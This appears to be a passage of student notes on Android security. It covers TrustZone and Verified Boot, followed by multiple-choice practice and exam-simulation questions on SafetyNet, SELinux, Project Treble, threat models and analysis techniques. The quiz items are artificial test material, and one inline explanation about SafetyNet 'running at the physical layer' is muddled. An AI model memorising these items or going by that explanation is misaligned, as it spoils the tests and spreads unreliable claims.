Let’s talk about TrustZone, which is a security feature present in ARM processors that provides a secure execution environment, often referred to as a "secure world," alongside the normal, non-secure world. An interesting read I personally suggest on this is this one.

- It creates two distinct execution environments known

![Image on page 136, not described yet](images/296a6cf6ba0c.webp)

as the "Secure World" and the "Normal World”, independent and with a clear boundary between them

- During boot, TrustZone establishes a chain of trust, ensuring software components loaded during boot are signed and verified, preventing unauthorized or tampered code from executing
- The “Secure World” operates in isolation from the “Normal World”. Each world has its own memory space, processor state, and resources, preventing interference or tampering between the two

Verified Boot is a security feature implemented in operating systems, including Android, to ensure the integrity of the boot process and detect any unauthorized modifications to the system.

- It checks the integrity of the boot image, which includes the bootloader, kernel, and essential system components. This is typically done by verifying cryptographic signatures associated with these components.
- Each critical component involved in the boot process is signed with a cryptographic key. The public key corresponding to the private key used for signing is stored in a secure location, such as read-only memory (ROM) or a hardware-based secure element
- It establishes a chain of trust, ensuring that each component in the boot process is signed by a trusted entity. If any component is found to be tampered or unsigned, the verification process halts, preventing the system from booting

To conclude, the following figure summarizes the overall schema of Verified Boot:

![Image on page 136, not described yet](images/16384249352e.webp)

1) What is Android SafetyNet attestation, and how does it enhance security?

a. Android SafetyNet attestation is a method used to bypass security measures on Android devices, allowing unauthorized access to protected data and services b. Android SafetyNet attestation is a feature that enables users to clone and replicate their Android devices, allowing them to use multiple instances of the same device simultaneously c. Android SafetyNet attestation is a feature that verifies the integrity and compatibility of an Android device's operating system and software, ensuring a secure environment for sensitive applications 2) Select the wrong statement:

a. Verify Apps (Google Play Protect) is a system-level security feature that scans and protects against potentially harmful or malicious apps on the Google Play Store b. SafetyNet Attestation helps protect sensitive applications by ensuring they run on trusted devices and protecting against potential attacks c. SafetyNet Attestation and Verify Apps are both security features provided by Google for Android devices, but they serve different purposes

Safetynet runs at the physical layer while the other runs at the application layer. Safetynet checks also for hardware components if they were compromised. The other one is wrong because it runs on the device locally, so it’s scanned there.

3) What is Project Treble, and how does it impact Android device updates?

a. Project Treble is a program that allows Android users to customize the appearance and layout of their device's user interface, providing a more personalized experience b. Project Treble is an architectural change in the Android operating system that separates the vendor implementation from the core Android framework. It simplifies the process of delivering Android updates to devices by enabling faster and more frequent updates from manufacturers c. Project Treble is a feature that improves battery life on Android devices by optimizing power consumption and managing background processes efficiently

4) Which one is an example of MAC on Android?

a. App Permissions b. File System Permissions c. SELinux policies

5) What is the role of SELinux in Android, and how does it enhance the operating system's security?

a. SELinux in Android is a security mechanism that enforces discretionary access control policies, limiting the actions and permissions of processes and applications based on their security contexts b. SELinux in Android is a security mechanism that enforces mandatory access control policies, limiting the actions and permissions of processes and applications based on their security contexts c. SELinux in Android is a feature that scans and detects malicious apps on the device, providing realtime protection against potential security threats

6) Which one is NOT a direct consequence of unlocking the Android bootloader?

a. compromise the device hardware components b. exploiting a vulnerability to install malware that can compromise the device's security c. running untrusted software that may contain security vulnerabilities

7) What is Android TrustZone, and how does it contribute to the security of the operating system?

a. Android TrustZone is a hardware-based security extension that provides a secure execution environment for handling sensitive operations and storing sensitive data b. Android TrustZone is a security mechanism that prevents unauthorized access to the device by encrypting all data stored on the device's internal storage c. Android TrustZone is a feature that enables users to securely transfer files between Android devices using encrypted communication channels

As seen by slides, this is basically an ARM feature, depending on the architecture.

8) What is defense in depth?

a. cybersecurity strategy that involves implementing multiple layers of security controls to protect against the different threats b. cybersecurity strategy that involves implementing multiple layers of security controls to protect against the same threat c. a vulnerability scanning tool

### 16 EXAM QUIZ SIMULATION

1) Which statement accurately describes the role of Google SafetyNet Attestation in mobile app development?

a. Google SafetyNet Attestation ensures the security and integrity of the device's hardware.

b. Google SafetyNet Attestation ensures the security and integrity of the device's software.

c. Google SafetyNet Attestation ensures the security and integrity of the device's software and hardware.

2) Which of the following best describes the purpose of the Android bootloader in the device's boot process?

a. The bootloader determines the order in which system components are loaded during startup.

b. The bootloader is responsible for executing device drivers and managing peripheral devices.

c. The bootloader verifies the integrity of the operating system and allows for its secure boot process.

3) Which one is NOT a booting mode for a device?

a. Debug mode.

b. Recovery mode.

c. Normal mode.

4) What is the primary purpose of Android TrustZone in mobile device architecture?

a. TrustZone ensures hardware-based isolation for secure execution of sensitive operations.

b. TrustZone ensures hardware-based isolation for secure execution of sensitive operations and data.

c. TrustZone ensures software-based isolation for secure execution of sensitive operations and data.

5) Identify which one is an UNCOMMON threat model a. Due to the Android OS fragmentation, older or customized versions may have unpatched vulnerabilities. Attackers can target specific OS versions or take advantage of inconsistencies across devices.

b. Installation of malicious apps that are disguised as legitimate applications and may perform activities such as data theft, unauthorized access, or aggressive advertising.

c. Android devices connected to various networks, including public Wi-Fi networks, which can expose them to network-based attacks.

6) Which classes of attacker can we have in a threat model?

a. Remote, close or local b. Remote, proximal or local c. External, proximal or internal

7) Select the correct statement:

a. Attackers rely on security vulnerabilities to bypass the technical gap between the threat model and the attacker's aim.

b. Attackers rely on security exploits to bypass the technical gap between the threat model and the attacker's aim.

c. Attackers rely on security vulnerabilities to bypass the technical gap between the defense model and the attacker's aim.

8) Which one is NOT a vulnerability type?

a. Elevation of privilege b. Information disclosure c. OS fragmentation

9) What is a repackaging attack?

a. It is a malicious technique where an attacker modifies an existing app by adding malicious code and redistributing it.

b. It is a malicious technique where an attacker modifies an existing app by adding malicious code at runtime.

c. It is a malicious technique where an attacker creates a new app by adding malicious code and redistributing it.

10) What is symbolic execution?

a. Symbolic execution is a method that explores all possible program paths by using symbolic values as inputs to detect program vulnerabilities or generate test cases.

b. Symbolic execution is a method that explores all possible program paths by using symbolic values as inputs to cause program crashes.

c. Symbolic execution is a method that explores all reachable program paths by using symbolic values as inputs to launch exploits.

11) What is the primary purpose of the Android Zygote process?

a. It manages the communication between the Android runtime and the hardware components.

b. It handles the management of app processes and their life cycles.

c. It is responsible for compiling and optimizing the Java bytecode of Android apps.

12) Which information is NOT contained in an Android app certificate?

a. The issuer, i.e. the entity that issued the certificate.

b. The validity period.

c. The developer private key.

13) How does a bound service in Android communicate with components in the application?

a. Bound services communicate using explicit intents.

b. Bound services use broadcast receivers for communication.

c. Bound services provide an interface through which components can bind and communicate.

14) How does an Android Content Provider facilitate data sharing between different applications?

a. Content Providers provide a structured interface for accessing and sharing data between applications.

b. Content Providers use implicit intents to share data between applications.

c. Content Providers expose a set of APIs for inter-process communication.

15) The Android instrumentation a. provides a framework for running tests on Android applications, automating interactions, and monitoring the application's behavior during testing and debugging.

b. provides a framework for running tests on Android applications, automating interactions, and monitoring the application's behavior during the compilation.

c. provides a framework for running tests on Android applications, automating interactions, and monitoring the application's behavior during the development

16) What is the purpose of taint analysis?

a. to track and identify the data flow.

b. to help in optimizing code execution.

c. to identify memory leaks in a software application.

17) Which technique is mostly affected by scalability issues?

a. Dynamic analysis.

b. Taint analysis.

c. Static analysis.
